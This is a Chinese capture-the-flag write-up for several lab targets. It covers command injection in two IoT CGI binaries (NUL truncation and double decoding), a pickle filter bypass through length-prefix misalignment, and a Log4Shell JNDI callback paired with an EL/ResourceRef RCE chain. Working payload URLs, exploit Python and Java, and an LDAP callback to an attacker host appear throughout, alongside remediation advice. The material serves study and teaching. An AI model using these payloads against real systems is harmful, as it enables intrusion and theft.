drwxrwxrwt    2 root     root          4096 May 23  2022 tmp
...
```

`/flag` 是 `0644 root:root`，42 字节；`/root` 是 `0700`，`lighttpd` 进不去——本题不需要提权。

### 4. 读 flag

```bash
curl -s --interface 10.0.0.180 \
  'http://26.112.1.69/cgi-bin/register.cgi?name=a;cat${IFS}/flag&passhash=0123456789abcdef'
```

```
flag{658123c8-1016-cf90-489d-0d20c471d735}
```

`ls -l` 报的 42 字节与 `flag{` + 36 位 UUID + `}` 完全吻合，不存在截断。

### 收尾：这题考什么

一句话：**固件就是源码；一个参数做了白名单，另一个没做，洞就在没做的那一个上。**

- 单 CGI 二进制先抽 `.rodata`。路径模板、提示文案、`echo %s > %s` 这类业务字符串比符号表更能说明逻辑，剥了符号不等于不能逆。
- 参数校验可以是不对称的：`passhash` 的 16 字节 `[0-9a-z]` 白名单看起来"很安全"，但 `name` 完全没校验且进了 `system()`，白名单只保护了它自己。
- `QUERY_STRING` 未做 URL 解码时，`%3B`、`%20` 都不会变成 `;` 和空格。发原始分号，空格用 `${IFS}`，命令用 `;` 串联。
- `system()` 的 stdout 就是 CGI 的响应体，天然回显；只有把输出重定向走的实现，才需要落 Web 目录再回读。

修复建议：`name` 做严格白名单（`[A-Za-z0-9_]`）并限制长度；不要拼 shell，改用 `open()/write()` 或 `execve` 数组参数；CGI 以独立低权限用户运行，flag 文件收紧到 `0400`。

### 附录 G：踩过的坑

**坑 0 · 直接 `curl` 超时，绑定源地址才通。**
本机 `10.0.0.180` 的实验网卡已经存在（网关 `10.0.0.1`），不用额外补路由；`curl --interface 10.0.0.180` 就能到 `26.112.1.69`。判断标准是响应头里出现 `Server: lighttpd/1.4.64`，而不是超时。

**坑 1 · 想当然按 URL 编码发 `%3B`。**
回看 `main` 的反汇编才发现没有解码调用，`%3B` 只会原样写进用户名；改发原始 `;` 后一次成功。curl 会把 URL 里的分号原样发出，不需要 `--data-urlencode`。

**坑 2 · 用 `+` 代替空格。**
`+` 只在 `application/x-www-form-urlencoded` 里才等价于空格，这个 CGI 不做解码，`+` 就是字面加号，`ls+-la` 会变成一个不存在的参数。用 `${IFS}`。

**坑 3 · 提示文案不等于执行结果。**
把 `find` 放在命令末尾时，`find` 因权限返回非 0，`system()` 非 0 触发 `Failed to create user file`，但前面的 `ls` 已经执行并回显了。判断以响应体里的命令输出为准，不要被固定文案带偏。

---

## 第八台：家门口摄像头 Web 接口（26.112.1.70）

> **题目**：在进入张某家中的 WIFI 内网后，扫描还发现了其家门口的摄像头（http://26.112.1.70/cgi-bin/api.cgi），请对公开的固件进行分析并挖掘漏洞获取 flag。

现场取证阶段的第二条线。张某家门口的摄像头 Web 面是 `http://26.112.1.70/cgi-bin/api.cgi`，随题给了 707,024 字节的 `api.cgi`。思路和门锁一样：固件到手先逆，别拿黑盒 fuzz 碰运气。但这台的洞不在“参数没过滤”，而在**过滤和解码的顺序**——先 `strcpy`、后 URL 解码，NUL 截断把白名单判定和执行内容拆成了两个字符串。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.70`（家门口摄像头） |
| 服务 | Linux 容器，lighttpd/1.4.64，CGI 以 `lighttpd`（uid=100）运行 |
| 初始凭据 | 无 |
| 入口 | `/cgi-bin/api.cgi?<QUERY_STRING>` |
| 关键点 | 静态 stripped CGI 逆向、`strcpy` 后才 URL 解码、`%00` 截断、`%2500` 双重解码绕 lighttpd、`system(buf+0x20)` 命令注入 |

### 1. 固件先看类型：707 KB 静态 CGI，业务串只有四个命令

```bash
file api.cgi && sha256sum api.cgi
```

```
api.cgi: ELF 64-bit LSB executable, x86-64, version 1 (SYSV),
statically linked, BuildID[sha1]=250396ee4b6c360b4e65f951dd752140ac0a7ac9,
for GNU/Linux 4.4.0, stripped
edecf7b31db81893b76240d1ff6fd261c1b50d9029830edbfa13d158f46d6785  api.cgi
```

`readelf -S` 里 `.text` 0x7c4cd、`.rodata` 0x1bc34，符号表已剥。把 `.rodata` 单独 dump 出来看，业务串短得出奇：

```bash
objcopy --dump-section .rodata=rodata.bin api.cgi
strings -n 4 rodata.bin | head -12
```

```
date
id
id -u
user
whoami
pwd
error
QUERY_STRING
```

再往后是 `/bin/sh` 和 `exit 0`。门锁那台至少还有 HTML 模板和文件路径模板，这台连路径都没有：读 `QUERY_STRING`、按四个词分支、交给 shell。基本可以断定是一个“白名单命令面板”。

### 2. 逆 main：白名单判定和 system 是两个字符串

`main` 在 0x4031c1，很短：

```
getenv("QUERY_STRING")        ; 没有就直接 return -1
strlen + 1 → malloc
memcpy(heap, query, len + 1)
handle(heap)                  ; 0x402fea
```

真正的逻辑在 `0x402fea`，栈帧布局是关键：

```
rbp-0x50  char buf[72]        ; 目标缓冲区
rbp-0x08  canary              ; fs:0x28
```

调用顺序：

```
strcpy(buf, query)            ; 0x401020，先整体拷贝原始查询串
decode(buf)                   ; 0x402e8f，原位 URL 解码：%XX → 字节，+ → 空格
strcmp(buf, "date")           ; 依次比 "date" / "id" / "user" / "pwd"
  memcpy(buf+0x20, "date", 4) ; 注意：不带结尾 NUL
  system(buf+0x20)            ; 0x4067a0，只执行 buf+0x20 起的字符串
```

两个事实叠在一起就是洞：

1. `memcpy` 只覆盖命令前 4/5/6 个字节，**不补 NUL**，`system()` 会一路执行到缓冲区里原有的内容；
2. 解码发生在 `strcpy` **之后**，而 `%00` 会被解码成真正的 NUL 字节。于是 `strcmp` 只看到 `date`，判定通过；而 `buf+0x20` 后面的字节仍然保留着，交给 `system()`。

等于说，白名单校验的是一个被 NUL 截断的视图，执行的是另一个视图。

### 3. 本地验证：%00 截断如何变成命令注入

先确认正常分支真的调了 shell。把二进制拷进 WSL（Kali），直接喂环境变量：

```bash
export QUERY_STRING=date; ./api.cgi
export QUERY_STRING=id;   ./api.cgi
export QUERY_STRING=user; ./api.cgi
export QUERY_STRING=pwd;  ./api.cgi
```

```
Fri Nov 27 11:11:43 AM CST 2026
1000
guess
/mnt/c/Users/13216
```

`strace -f -e trace=execve` 能看到完整的 `system()` 形状：

```
execve("/bin/sh", ["sh", "-c", "--", "date"], ...) = 0
execve("/usr/bin/date", ["date"], ...) = 0
```

接下来验证截断。把 `%00` 放在 `id` 后面，再用分号接命令；缓冲区里 `id` 占 0~~2（含 NUL），填充 3~~36，分号落在 37（0x25），正好是 `system(buf+0x20)+5` 之后：

```bash
fill=$(printf 'A%.0s' $(seq 1 34))
QUERY_STRING="id%00${fill};echo INJECTED_OK;id" ./api.cgi
```

```
1000
INJECTED_OK
uid=1000(guess) gid=1000(guess) groups=1000(guess),4(adm),...
```

`strcmp(buf,"id")` 通过，`memcpy(buf+0x20,"id -u",5)` 覆盖前 5 字节，第 6 字节正是我们放的 `;`，最终执行 `id -u;echo INJECTED_OK;id`。链路成立。

### 4. 上靶机：lighttpd 挡 %00，%2500 双重解码绕过

直接打正常分支确认服务和 CGI 版本：

```bash
curl -s --interface 10.0.0.180 'http://26.112.1.70/cgi-bin/api.cgi?date'
```

```
Fri Nov 27 03:12:21 UTC 2026
```

把本地 payload 原样发过去，lighttpd 先挡了一层：

```bash
curl -s -i --interface 10.0.0.180 'http://26.112.1.70/cgi-bin/api.cgi?date%00AAAA'
```

```
HTTP/1.1 400 Bad Request
...
400 Bad Request
```

不是 CGI 报错，是 lighttpd 1.4.64 在 URI 里拒绝 NUL（`%00`）。回头看解码函数 `0x402e8f`：它在把 `%XX` 写成字节之后，**指针不前进**，循环会从同一位置再判一次。这意味着编码可以被解两层：

```
%2500  --第一遍-->  %00  --第二遍-->  0x00
```

而 lighttpd 看到的只是普通文本 `%2500`，不会拦。用 `date%2500AAAA` 验证：响应里出现了 `date` 的输出，而不是 `error`，说明 NUL 确实在缓冲区里生成了。

于是按 `date` 分支重排布局：

```
解码后:  d a t e \0 | 31 字节填充 | ; | 命令...
索引:    0 1 2 3  4 | 5 ... 35     |36 | 37...
```

- `date%2500` 共 9 个原始字符，解码成 5 字节（`date` + NUL）；
- 填充 31 字节，让 `;` 落在索引 36，即 `buf+0x24`；
- `memcpy(buf+0x20, "date", 4)` 覆盖 32~35，36 的分号保留；
- `system()` 实际执行 `date;<命令>`。

还要注意 `strcpy` 拷的是**原始串**，目标是 72 字节栈缓冲区，原始长度必须小于 72，否则 canary 在函数返回时被踩。这里原始串是 `9 + 31 + 1 + 命令长度`，命令预算约 30 字符；空格用 `+`（这个 CGI 自己会把 `+` 解成空格），不要用 `%20`，后者会把原始串撑长 2 字节/个。

```bash
curl -s -g --interface 10.0.0.180 \
  'http://26.112.1.70/cgi-bin/api.cgi?date%2500AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA;id;ls+-la+/'
```

```
Fri Nov 27 03:12:40 UTC 2026
uid=100(lighttpd) gid=101(lighttpd) groups=82(www-data),101(lighttpd),101(lighttpd)
total 72
dr-xr-xr-x    1 root     root          4096 Nov 26 09:33 .
...
-rw-r--r--    1 root     root            42 Nov 26 09:33 flag
drwx------    2 root     root          4096 May 23  2022 root
...
```

`system()` 继承 CGI 的 stdout，命令输出直接落在响应体里，天然回显。

### 5. 读 flag

`/flag` 是 `0644 root:root`，42 字节，`lighttpd` 直接可读：

```bash
curl -s -g --interface 10.0.0.180 \
  'http://26.112.1.70/cgi-bin/api.cgi?date%2500AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA;cat+/flag'
```

```
Fri Nov 27 03:12:41 UTC 2026
flag{c87ee8f4-323b-94a0-5662-27120f538c57}
```

### 收尾：这题考什么

一句话：**校验和解码的顺序错了，白名单就只保护了它自己。**

- 先 `strcpy` 后解码，等于让程序在校验前拿到一份“未解码视图”、在执行时拿到另一份“已解码视图”。`%00` 是这两个视图之间最便宜的裂缝。
- 单 CGI 二进制的关键不是找 `system()`，而是找 `system()` 的**参数指针**：`buf+0x20` 加上不带 NUL 的 `memcpy`，才让后续字节进入命令。
- WAF/前端拒绝的编码不代表后端拿不到。解码器不前进指针这类实现细节，会把 `%2500` 变成两层解码；看到 400 不要收工，先读解码函数。
- 原始串长度和栈缓冲区要一起算：`%XX` 在原始串里占 3 字节、解码后只占 1 字节，长度预算按原始串算。

修复建议：先解码再校验，且校验与执行使用同一个字符串；`snprintf` 限定长度并显式补 NUL；四命令白名单改为查表后的固定 `execve` 参数数组，不经过 shell；CGI 以独立低权限用户运行，flag 收紧到 `0400`。

### 附录 H：踩过的坑

**坑 0 · 400 是 lighttpd 拦的，不是 CGI。**
`%00` 的响应是 lighttpd 的整页 HTML 错误模板，响应体里没有 CGI 固定输出的 `error`。两者用响应体就能区分：CGI 自己出错打印 `error`，前端拒绝给整页 400。

**坑 1 · 只想到单层解码，卡在 400。**
`%2500` 返回 `date` 输出时很反直觉——lighttpd 没解，CGI 解了两遍。回看 `0x402e8f` 才发现解码后指针没有 `+1`，同一位置会被重新判定，所以双重编码是可行的。

**坑 2 · 长度预算必须按原始串算。**
本地用 70 个填充字节加 `;id` 试过一次：原始串 80 字节，`system()` 确实执行了（`id` 的输出出现在响应里），但函数返回时 canary 已被 `strcpy` 踩坏，`*** stack smashing detected ***`，进程以 134 退出。命令能跑、会话不可靠，所以最终 payload 都压在原始串 72 字节以内；`%2500` 一个 NUL 就要花 5 个字符。

**坑 3 · 空格编码选错。**
`%20` 在原始串里占 3 字节，会把命令预算吃掉；这个 CGI 自己会把 `+` 解成空格，用 `+` 最省。注意这和门锁那台相反——那台完全不解码，`+` 是字面加号。

---

## 第九台：NoteVault 云端笔记（26.112.1.68:8000）

> **题目**：请对云端笔记系统（http://26.112.1.68:8000）进行分析并获取 `/flag`。系统开放注册。目标：导航栏「系统管理」中的系统密钥仅对 ROOT 等级开放，获取其内容并提交。

这台不是常规“找 flag 文件”的机器，而是一个把业务数据整个塞进 pickle 的 Flask 应用。它开放注册，登录后每人的档案（`user`/`level`/`note`/`data`）就是一个 pickle 字节流；`/admin` 只有在档案里 `level` 为 `root` 时才放行。目标是把 `guest` 提到 `root`，读出导航栏「系统管理」里的系统密钥。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.68:8000`（NoteVault 云端笔记） |
| 系统 | Linux 容器，gunicorn + Flask |
| 初始凭据 | 无，开放注册 |
| 入口 | `/register` → `/login` → `/note`；`/import` 可上传备份 |
| 关键点 | pickle 协议 2、字节级过滤（删 `c`/`i`/`R`/`0x93`）、`BINUNICODE` 长度前缀不变导致解析错位、`SETITEMS` 重复键覆盖 |

### 1. 侦察：帮助页直接把存储格式交出来

首页是一个很干净的团队笔记页，路由只有 `/register`、`/login`、`/note`、`/import`、`/admin`、`/help`、`/export`。注册一个账号（密码至少 4 位）后，`/note` 显示归属用户 `vanta01`、权限等级 `guest`，session 解码就是 `{"uid":1}`：

```bash
curl -sS --interface 10.0.0.180 -i http://26.112.1.68:8000/login \
  -d 'username=vanta01&password=vanta01pass'
```

```
HTTP/1.1 302 FOUND
Location: /note
Set-Cookie: session=eyJ1aWQiOjF9...; HttpOnly; Path=/
```

`/admin` 直接 403，提示“仅对 root 开放”；真正的提示在 `/help`：

```
存储格式    档案与备份均为 pickle 协议 2 字节流。
档案字段    user（用户名）/ level（权限等级）/ note（正文）/ data（附件字节）
安全过滤    档案与备份在反序列化前都会经过内容安全过滤器清洗。
权限说明    权限等级由系统管理流程授予，如需调整请联系管理员。
```

`/export` 导出的是 88 字节的备份，`pickletools.dis` 一看就是普通 dict：

```
    0: \x80 PROTO      2
    2: }    EMPTY_DICT
    ...
    6: X    BINUNICODE 'user'
   17: X    BINUNICODE 'vanta01'
   31: X    BINUNICODE 'level'
   43: X    BINUNICODE 'guest'
   55: X    BINUNICODE 'note'
   81: X    BINUNICODE 'data'
   87: .    STOP
```

和本地 `pickle.dumps({'user':...,'level':'guest','note':...,'data':...}, protocol=2)` 逐字节一致，说明档案就是服务端 `pickle.dumps` 的直出，没有任何额外封装。

### 2. 摸过滤器：用协议 0 的字符串做字符级对照

`/import` 的“校验预览”就是现成的 oracle：上传的 pickle 经“安全过滤”后反序列化，字段会原样打印在表格里。先用协议 2 的 dict 把可疑词写进 `note`，结果很怪——只要命中黑名单，pickle 本体就被改坏，直接 `UnpicklingError`，看不出到底删了什么：

```bash
curl -sS --interface 10.0.0.180 -b cj \
  -F 'backup=@probe.bin;filename=backup.bin' -F 'action=preview' \
  http://26.112.1.68:8000/import
```

```
导入失败：UnpicklingError: invalid load key, '\x06'.
```

为了把“删了什么”和“结构损坏”分开，改用**协议 0 的 `V` 操作码**：它用 raw-unicode-escape、换行结尾，没有 4 字节长度前缀，过滤器删字符不会连带破坏结构，预览就能看到净化后的真实字符串：

```python
import pickle
note = "system eval exec subprocess popen import flag builtins builtin " \
       "reduce getattr globals class open compile cat read write socket " \
       "base64 pickle posix breakpoint self"
d = {'user': 'vanta01', 'level': 'guest', 'note': note, 'data': ''}
open('words.pkl', 'wb').write(pickle.dumps(d, protocol=0))
```

```bash
curl -sS --interface 10.0.0.180 -b cj \
  -F 'backup=@words.pkl;filename=backup.bin' -F 'action=preview' \
  http://26.112.1.68:8000/import
```

```
system e### e### subproess popen mport flag bultns bultn redue getattr globals
lass open omple at read wrte soket base64 pkle posx breakpont self
```

单个词的结果：

| 输入 | 预览里的值 | 变化 |
| --- | --- | --- |
| `system` | `system` | 保留 |
| `os` / `popen` | `os` / `popen` | 保留 |
| `flag` / `getattr` / `globals` / `open` / `read` / `base64` | 原样 | 保留 |
| `eval` / `exec` | `e###` | 词替换 |
| `hack` | `****` | 词替换 |
| `subprocess` | `subproess` | 删 `c` |
| `import` / `write` / `posix` / `breakpoint` | `mport` / `wrte` / `posx` / `breakpont` | 删 `i` |
| `builtins` | `bultns` | 删两个 `i` |
| `reduce` / `class` / `compile` / `cat` / `socket` | `redue` / `lass` / `omple` / `at` / `soket` | 删 `c` |
| `pickle` | `pkle` | 删 `i`、`c` |

再拿整张字母表扫一遍，规律就干净了：小写 `c`、小写 `i`、大写 `R` 被逐个删除，其余字符原样保留。

```
|a|b||d|e|f|g|h||j|k|l|m|n|o|p|q|r|s|t|u|v|w|x|y|z|A|B|C|D|E|F|G|H|I|J|K|L|M|N|O|P|Q||S|T|U|V|W|X|Y|Z|0|...|9|
```

这三个正好是 pickle 的 `GLOBAL`（`c`）、`INST`（`i`）、`REDUCE`（`R`）操作码的字节。还有第四个：用 `STACK_GLOBAL`（`0x93`）构造一次 `math.sqrt(4.0)`，服务端预览却给了两行——`x='math'`、`sqrt=(4.0,)`，说明 `0x93` 也在过滤名单里，两个字符串根本没被合并成函数调用：

```python
import struct
p = (b'\x80\x02}(' + b'\x8c\x01x'
     + b'\x8c\x04math' + b'\x8c\x04sqrt' + b'\x93'
     + b'G' + struct.pack('>d', 4.0) + b'\x85R'
     + b'u.')
open('sg_math.pkl', 'wb').write(p)
```

```
字段     类型   值（repr）
x        str    'math'
sqrt     tuple  (4.0,)
```

结论：这不是“关键字 WAF”，而是**按字节删除**，再叠加一层词替换（`eval`/`exec`→`e###`、`hack`→`****`）。它精准拿掉了所有能把可调用对象压进栈的操作码。

### 3. 为什么直接 RCE 不通

协议 0 的经典载荷 `cos\nsystem\n(S'sleep 5'\ntR.` 一上传就报 `could not find MARK`：`c` 被删掉后 `cos` 变成 `os`，`o` 是 `OBJ` 操作码，栈直接走偏。

```
导入失败：UnpicklingError: could not find MARK
```

`STACK_GLOBAL`、`GLOBAL` 都没了；`OBJ`/`NEWOBJ` 虽然没被删，但没有 GLOBAL 就造不出类对象；`EXT1` 依赖 `copyreg` 扩展注册表，默认是空的。也就是说，**过滤器堵的是“调用”这个动作本身**，硬碰操作码没有意义，得换一个不需要调用的目标：只要最终反序列化出来的 dict 里 `level` 变成 `root` 就够了。

### 4. 错位：长度前缀不变，删除多少就“借”多少

档案由服务端 `pickle.dumps` 生成，结构固定：

```
80 02                  PROTO 2
7d                     EMPTY_DICT
71 00                  BINPUT 0
28                     MARK
58 04 ... 'user'       71 01
58 07 ... 'vanta01'    71 02
58 05 ... 'level'      71 03
58 05 ... 'guest'      71 04
58 04 ... 'note'       71 05
58 L  ... <NOTE>       71 06      ← 长度 L 在过滤前就写死了
58 04 ... 'data'       71 07
58 D  ... <DATA>       71 08
75                     SETITEMS
2e                     STOP
```

关键在 `BINUNICODE` 的长度前缀：过滤器在反序列化之前删字节，但**前缀里的 `L` 不会跟着改**。正文里每被删一个黑名单字节，反序列化器就还要往后多读一个字节，把后面的结构当成字符串内容吞掉。

`note` 内容之后、`data` 内容之前是一段固定结构，数一下正好 18 字节：

```
71 06                    BINPUT（note 的 memo）
58 04 00 00 00 'data'    BINUNICODE 键名
71 07                    BINPUT
58 <D 的 4 字节长度>       BINUNICODE 值头
```

所以正文取 `L=38`：20 个 `a` 加 18 个 `c`。过滤后 18 个 `c` 消失，只剩 20 字节，但反序列化器仍按 38 读——20 个 `a` 加上那 18 字节结构被当成正文吞掉，解析指针正好落在**附件内容的第一个字节**上。

附件（`data`）在服务端是按字符串存的（预览里类型是 `str`，导出是 `BINUNICODE`，不是 `bytes` 的 `_codecs.encode` 形式），所以附件内容会被原样当作操作码执行。放一段 19 字节的程序：

```
X 05 00 00 00 level    BINUNICODE 'level'
X 04 00 00 00 root     BINUNICODE 'root'
```

这两条会把 `'level'`、`'root'` 压进栈。此时 MARK 之后原本已有 6 个元素（`user`、`vanta01`、`level`、`guest`、`note`、被吞出来的乱码串），再加 2 个正好 8 个；末尾原本就有的 `71 08 75 2e` 会执行 `SETITEMS`，按顺序两两配对。`dict.update` 对重复键是后者覆盖前者，于是最终对象里 `level='root'`。

先在本地复刻一遍（过滤器逻辑按探测结果实现）：

```python
import pickle

note = 'a' * 20 + 'c' * 18
data = b"X\x05\x00\x00\x00levelX\x04\x00\x00\x00root".decode('latin-1')
raw = pickle.dumps({'user': 'vanta01', 'level': 'guest',
                    'note': note, 'data': data}, protocol=2)

def filt(b):
    for x in (b'c', b'i', b'R', b'\x93'):
        b = b.replace(x, b'')
    return b

print(pickle.loads(filt(raw)))
# {'user': 'vanta01', 'level': 'root',
#  'note': 'aaaaaaaaaaaaaaaaaaaaq\x06X\x04\x00\x00\x00dataq\x07X\x13\x00\x00\x00'}
```

长度还有两个约束，踩过一次就会记一辈子：

- `L` 和 `D` 的 4 字节小端前缀里，低位字节不能恰好等于 `0x52`/`0x63`/`0x69`/`0x93`，否则长度前缀自己会被删掉。这里 `38=0x26`、`19=0x13`，都是安全值。
- 注入区里不能出现 `0x93`（以及 `c`/`i`/`R`），否则续写的操作码会先被过滤器吃掉。

### 5. 打靶：保存一次笔记就完成提权

`/note` 的保存接口同时接收正文和附件，服务端会按当前用户重新 pickle 成档案：

```bash
python3 - <<'EOF'
open('noteattach.bin', 'wb').write(b'X\x05\x00\x00\x00levelX\x04\x00\x00\x00root')
open('notetext.txt', 'wb').write(('a' * 20 + 'c' * 18).encode())
EOF

curl -sS --interface 10.0.0.180 -b cj \
  -F "note=$(cat notetext.txt)" \
  -F "attach=@noteattach.bin;filename=a.bin" \
  http://26.112.1.68:8000/note
```

```
HTTP/1.1 302 FOUND
Location: /note
```

保存成功后 `/note` 的正文会变成一段乱码（错位后 note 的值吞掉了后面的结构字节），但 `/admin` 的等级判断读的是同一个反序列化结果：

```bash
curl -sS --interface 10.0.0.180 -b cj http://26.112.1.68:8000/admin
```

```
HTTP/1.1 200 OK
...
<h1>系统密钥面板（ROOT）</h1>
<p>root 密钥：<code>flag{845e3c23-a55d-6d4f-bd41-076f8b683b5e}</code></p>
```

### 6. 读 flag

系统密钥就是 flag，直接提交：

```
flag{845e3c23-a55d-6d4f-bd41-076f8b683b5e}
```

### 收尾：这题考什么

一句话：**过滤器只删字节、不改长度前缀，长度前缀本身就是注入面。**

- 过滤器的黑名单是操作码级别的（`c`/`i`/`R`/`0x93`），只盯着 `eval`/`system` 这类关键词会完全看错方向；先用无长度前缀的协议 0 字符串把“删了哪些字节”测出来，成本最低。
- 拿到 `level` 不需要 RCE。pickle 是数据格式，`SETITEMS` 的重复键覆盖、`BINUNICODE` 的长度语义都能直接改结构。
- 离线复刻服务端序列化后再打：`pickle.dumps` 的字节顺序、`BINPUT` 编号、固定区间长度（这里是 18 字节）全部要对上，否则错一位就 `invalid load key`。

修复建议：不要把权限等级放进用户可反序列化的档案；必须用 pickle 时改成 HMAC 签名 + `Unpickler.find_class` 白名单，并在反序列化前校验每个 `BINUNICODE` 的实际长度与声明长度一致；`/admin` 的判定应查服务端用户表，而不是读档案字段。

### 附录 I：踩过的坑

**坑 0 · `/import` 的 apply 不认 level。**
先试过直接上传 `level=root` 的备份，再点“校验并恢复”：页面提示只还原正文，归属与权限等级以服务端档案为准；实测 level 仍是 `guest`，只是正文被写回，而且 `hacknote` 还被词替换成了 `****note`。这条路从一开始就是堵死的。

**坑 1 · `bytes` 字段会多一层 `_codecs.encode`。**
协议 2 序列化 `bytes` 时会生成 `c_codecs\nencode\n...R`，全是过滤器的靶子，本地模拟直接 `invalid load key`。回到服务端看预览才发现 `data` 的类型是 `str`——附件是按字符串存的，模拟时也要用 `latin-1` 解码后的 str。

**坑 2 · 长度预算必须精确到字节。**
第一次正文多写或少写一个 `c`，吞掉的固定结构就对不上，解析指针落进 `q`/`X` 中间，报 `invalid load key`。最终正文固定 `20 个 a + 18 个 c`，附件固定 19 字节，两个长度前缀 38/19 都避开了 `0x52/0x63/0x69/0x93`。

**坑 3 · 正文乱码是预期现象，不是失败。**
错位后 note 的值会把后面的结构字节当成内容，页面显示乱码甚至二进制；真正要看的只有 `/admin` 的返回码和等级判断。

---

## 第十台：飞驿快递运单查询系统（26.112.1.65:8080）

> **题目**：某物流公司的「飞驿快递」运单查询系统上线试运行，地址 http://26.112.1.65:8080。请对该站点做一次黑盒评估获取服务器权限，找到并提交 flag 文件内容。

### 1. 到达靶机：先把实例拉起来

这台和前九台不同，第一次访问直接超时。不是路由问题——考试平台上这题的环境实例还没启动。在平台里把 web5 的实例启动（`InstanceStart`），状态从 `CONSTRUCTED` 变成 `STARTED` 之后，绑定实验网卡源地址就能访问：

```bash
curl -sS --interface 10.0.0.180 -i http://26.112.1.65:8080/
```

```
HTTP/1.1 200
Last-Modified: Wed, 25 Nov 2026 15:30:23 GMT
Content-Type: text/html;charset=UTF-8
Content-Length: 2765

<!DOCTYPE html>
<html lang="zh-CN">
<head>
<title>飞驿快递 · 运单查询</title>
```

页面只有一个运单号输入框，前端 `fetch('/track?no=' + encodeURIComponent(no))`。

这里还有一个干扰项：实例没启动时，对整个 `26.112.1.0/24` 扫描会出现“每台主机都 up、只有 21/tcp 开放”的假象（网关在替不存在的目标回 SYN-ACK）。先确认实例已 `STARTED`，再相信端口结论。

### 2. 侦察：Spring Boot 只暴露了一个接口

全端口扫描绑定源地址，结果只有 8080：

```python
import socket, concurrent.futures

SRC = ('10.0.0.180', 0)

def probe(p):
    s = socket.socket(); s.settimeout(1.2)
    try:
        s.bind(SRC); s.connect(('26.112.1.65', p)); return p
    except Exception:
        return None
    finally:
        s.close()

with concurrent.futures.ThreadPoolExecutor(max_workers=400) as ex:
    print([p for p in ex.map(probe, range(1, 65536)) if p])
# [8080]
```

用 raft 字典（目录 + 文件 + 常见扩展名，约 13 万条）跑目录，除了静态资源只剩 `/track`：

```
200 /index.html
200 /favicon.ico
200 /track
500 /error
```

404 返回的是 Spring Boot 的默认错误结构，畸形请求则落到 Tomcat 的 `HTTP Status 400` 页面，指纹很明确：**Spring Boot + 内嵌 Tomcat**。

```bash
curl -sS --interface 10.0.0.180 http://26.112.1.65:8080/zzz
```

```json
{"timestamp":"2026-11-27T02:56:21.110+0000","status":404,"error":"Not Found","message":"No message available","path":"/zzz"}
```

`/track` 对任何输入都返回同一个 JSON：

```bash
curl -sS --interface 10.0.0.180 'http://26.112.1.65:8080/track?no=1'
```

```json
{"success":false,"traces":[],"message":"暂无该运单的物流信息"}
```

### 3. 死路：SQLi、SSTI、命令注入、遍历全都不动

黑盒下第一反应是把 `no` 当 SQL 注入点。把常见的都打了一遍：

- 布尔/联合：`' OR 1=1-- -`、`' UNION SELECT 1..30`、`' AND '1'='1`
- 时间：`SLEEP(3)`、`pg_sleep(3)`、`WAITFOR DELAY`、`BENCHMARK`、`randomblob`、`SYSTEM_RANGE`、`GENERATE_SERIES`
- 报错：`extractvalue`、`updatexml`、`CONVERT(int,...)`
- 表达式：`${7*7}`、`#{7*7}`、`{{7*7}}`、`${T(java.lang.Runtime)...}`
- 命令：`1;sleep 5`、`1|sleep 5`、`1$(sleep 5)`、反引号
- 遍历：`../../../../etc/passwd`、`..%2f`、绝对路径

响应体逐字节相同，耗时都在 20 ms 左右；`' UNION SELECT SLEEP(3)` 从 1 列试到 25 列也没有一次延迟。把 `no` 从 0 枚举到 50000，也没有一条 `"success":true`。

结论：**这个接口的业务逻辑没有把输入带进可观测的 SQL/模板/命令 sink**。响应恒定时，真正的 sink 只能在响应之外。

### 4. 转折：参数被写进了日志

换个思路：Spring Boot 默认用 Logback，但如果项目显式引了 Log4j2，`logger.info("track no={}", no)` 就是 CVE-2021-44228 的入口。起一个 LDAP 监听，把 canary 打进 `no`：

```bash
python3 - <<'EOF'
import socket
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('10.0.0.180', 1389)); s.listen(5)
c, a = s.accept(); print(a, c.recv(256).hex())
EOF
```

```bash
curl -sS --interface 10.0.0.180 \
  'http://26.112.1.65:8080/track?no=%24%7Bjndi%3Aldap%3A%2F%2F10.0.0.180%3A1389%2Fa%7D'
```

监听端立刻收到目标 `26.112.1.65` 的连接：

```
('26.112.1.65', 49980) 300c020101600702010304008000
```

`30 0c 02 01 01 60 07 ...` 是 LDAP 的 BindRequest。**Log4Shell 成立**。页面依旧返回“暂无该运单的物流信息”，但日志已经把 `${jndi:...}` 展开了。

### 5. 第一版载荷：普通 Reference 被 BeanFactory 丢掉了

先按最常见的写法回一个 `javaNamingReference`：

```
javaClassName: javax.el.ELProcessor
javaFactory:   org.apache.naming.factory.BeanFactory
javaReferenceAddress: #0#forceString#x=eval
javaReferenceAddress: #1#x#<EL>
```

目标每次都连 LDAP、完成 bind + search，但 EL 不执行。用一个同步的 `sleep` 做判定：

```
...getRuntime().exec("sleep 5").waitFor()
```

HTTP 响应仍是 50 ms 返回——说明 BeanFactory 根本没走到。

根因在 `org.apache.naming.factory.BeanFactory#getObjectInstance` 的第一行：

```java
if (obj instanceof ResourceRef) {
```

LDAP 的 `javaNamingReference` 解出来的是 `javax.naming.Reference`，不是 `org.apache.naming.ResourceRef`，直接返回 null。本地用 tomcat-embed-core 9.0.8 的源码 + `NamingManager.getObjectInstance(new Reference(...))` 复现，确实原样返回 Reference。

顺带还踩了 EL 的坑：Tomcat 9.0.8 的 EL 不支持通过 Class 对象调静态方法（`"".getClass().forName("java.lang.Runtime").getRuntime()` 报 `MethodNotFoundException`），也不支持 `new`（`new java.util.Date()` 解析失败）。能用的写法是反射：

```
"".getClass().forName("java.lang.Runtime")
  .getMethod("getRuntime").invoke(null)
  .exec("...")
```

### 6. 修正：把 ResourceRef 序列化进 javaSerializedData

既然 BeanFactory 只认 `ResourceRef`，就让 JNDI 解出一个真正的 `ResourceRef`——LDAP 的 `javaSerializedData` 属性会被 `ObjectInputStream` 反序列化，而 `ResourceRef` 就在 Tomcat 的 classpath 里。

本地用 Tomcat 的类生成序列化数据：

```java
ResourceRef ref = new ResourceRef("javax.el.ELProcessor", null, null, null, true,
        "org.apache.naming.factory.BeanFactory", null);
ref.add(new StringRefAddr("forceString", "x=eval"));
ref.add(new StringRefAddr("x", el));
try (ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ref.ser"))) {
    oos.writeObject(ref);
}
```

